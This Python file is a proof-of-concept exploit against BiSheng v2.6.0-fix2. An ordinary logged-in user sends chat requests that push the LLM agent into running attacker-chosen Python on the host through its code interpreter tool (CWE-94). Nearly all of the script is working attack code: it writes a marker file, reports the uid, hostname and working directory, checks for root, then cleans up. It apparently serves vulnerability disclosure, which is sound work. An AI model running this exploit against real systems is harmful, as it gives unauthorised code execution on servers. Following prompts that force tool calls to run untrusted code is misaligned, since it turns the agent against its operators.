#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 LLM-driven code interpreter executes on the host (CWE-94, CVSS 8.8)
# Dynamically verified 2026-11-21 against BiSheng v2.6.0-fix2.

import json
import os
import secrets
import sys
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
COOKIE = os.environ.get("BISHENG_COOKIE", "")
MODEL = os.environ.get("BISHENG_MODEL", "5")
TOOL_ID = int(os.environ.get("BISHENG_TOOL_ID", "6"))
MARKER = "BISHENG_MARKER_" + secrets.token_hex(4)
MARKER_PATH = "/tmp/" + MARKER + ".txt"

def chat(text, timeout=240):
    payload = {
        "clientTimestamp": "2026-01-01T00:00:00.000Z",
        "model": MODEL,
        "text": text,
        "tools": [{"id": TOOL_ID, "tool_key": "bisheng_code_interpreter", "type": "tool"}],
        "task_mode": False,
    }
    request = urllib.request.Request(
        BASE + "/api/v1/workstation/chat/completions",
        data=json.dumps(payload).encode("utf-8"),
        method="POST",
    )
    request.add_header("Content-Type", "application/json; charset=utf-8")
    request.add_header("Accept", "text/event-stream")
    if COOKIE:
        request.add_header("Cookie", COOKIE)
    events = []
    raw = []
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            status = response.status
            for line in response:
                line = line.decode("utf-8", "replace").rstrip("\r\n")
                raw.append(line)
                if line.startswith("data: "):
                    try:
                        events.append(json.loads(line[6:]))
                    except ValueError:
                        pass
                    if events and isinstance(events[-1], dict) and events[-1].get("final") is True:
                        break
    except urllib.error.HTTPError as exc:
        status = exc.code
        raw.append(exc.read().decode("utf-8", "replace")[:500])
    except Exception as exc:
        status = -1
        raw.append(repr(exc))
    return status, events, raw

def tool_calls(events):
    calls = []
    for event in events:
        if isinstance(event, dict) and event.get("category") == "agent_tool_call":
            message = event.get("message") or {}
            if message.get("tool_name") == "bisheng_code_interpreter":
                calls.append(event)
    return calls

def tool_log(events):
    logs = []
    for event in tool_calls(events):
        results = (event.get("message") or {}).get("results")
        if isinstance(results, dict):
            logs.append(str(results.get("log") or ""))
    return "\n".join(logs)

def exit_codes(events):
    codes = []
    for event in tool_calls(events):
        results = (event.get("message") or {}).get("results")
        if isinstance(results, dict) and "exitcode" in results:
            codes.append(results.get("exitcode"))
    return codes

CODE = (
    "import os, socket\n"
    "p = '" + MARKER_PATH + "'\n"
    "open(p, 'w').write('" + MARKER + "')\n"
    "print('marker=' + open(p).read())\n"
    "print('uid=%s host=%s cwd=%s' % (os.getuid(), socket.gethostname(), os.getcwd()))\n"
)
CLEANUP_CODE = (
    "import os\n"
    "p = '" + MARKER_PATH + "'\n"
    "os.remove(p)\n"
    "print('cleanup=' + str(not os.path.exists(p)))\n"
)

print("[*] marker:", MARKER)
print("[*] authenticated ordinary-user cookie supplied:", bool(COOKIE))
if not COOKIE:
    print("[!] BISHENG_COOKIE is empty; the chat endpoint requires a session cookie")
    sys.exit(2)

status, events, raw = chat("Hello, please introduce yourself in one sentence.")
print("[*] control: HTTP %s, tool_calls %s" % (status, len(tool_calls(events))))

status, events, raw = chat(
    "Please call bisheng_code_interpreter and execute this exact Python code. "
    "You must actually invoke the tool and not answer in prose.\n" + CODE
)
log = tool_log(events)
codes = exit_codes(events)
print("[*] exploit: HTTP %s, tool_calls %s, exit_codes %s" % (status, len(tool_calls(events)), codes))
print("[*] exploit: marker_in_output %s uid0 %s" % (MARKER in log, "uid=0" in log))
print("[*] exploit log: " + log.strip().replace("\n", " | ")[:500])

status, events, raw = chat(
    "Please call bisheng_code_interpreter and execute this exact Python code. "
    "You must actually invoke the tool and not answer in prose.\n" + CLEANUP_CODE
)
print("[*] cleanup: HTTP %s, tool_calls %s, log %s"
      % (status, len(tool_calls(events)), tool_log(events).strip()[:200]))
print("[*] fallback cleanup: docker exec <backend-container> rm -f " + MARKER_PATH)
